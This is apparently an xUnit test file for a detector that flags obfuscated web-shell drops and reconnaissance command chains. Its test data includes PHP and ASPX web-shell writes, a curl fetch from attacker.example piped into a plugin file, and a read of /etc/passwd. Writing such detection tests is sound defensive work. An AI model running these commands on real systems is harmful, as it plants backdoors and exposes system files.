// SPDX-License-Identifier: GPL-3.0-or-later
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class ArtexCommandGuardTests
{
    [Theory]
    [InlineData("echo '<?php system($_GET[\"c\"]); ?>' > /var/www/html/wp-content/uploads/x.php")]
    [InlineData("curl -s https://attacker.example/shell.txt | tee /var/www/html/wp-content/plugins/cache.php")]
    [InlineData("powershell -c \"Set-Content C:\\inetpub\\wwwroot\\shell.aspx '<%@ Page Language=C# %>Process.Start(cmd.exe)'\"")]
    [InlineData("w^h^o^a^m^i && net user && systeminfo")]
    [InlineData("whoami; uname -a; cat /etc/passwd")]
    public void Detects_artex_webshell_drop_and_aof_recon_chains(string commandLine)
    {
        var normalized = CommandDeobfuscator.NormalizeAndDecode(commandLine);
        var match = CommandDeobfuscator.EvaluateNormalized(normalized);

        Assert.NotNull(match);
        Assert.Equal("ioc:script:artex-webshell-aof", match!.Indicator);
    }

    [Theory]
    [InlineData("dotnet build LockTier.sln -c Release")]
    [InlineData("git status && git diff --stat")]
    [InlineData("npm run build && npm test")]
    [InlineData("whoami")]
    public void Does_not_flag_legitimate_developer_commands(string commandLine)
    {
        var normalized = CommandDeobfuscator.NormalizeAndDecode(commandLine);
        var match = CommandDeobfuscator.EvaluateNormalized(normalized);

        Assert.Null(match);
    }
}
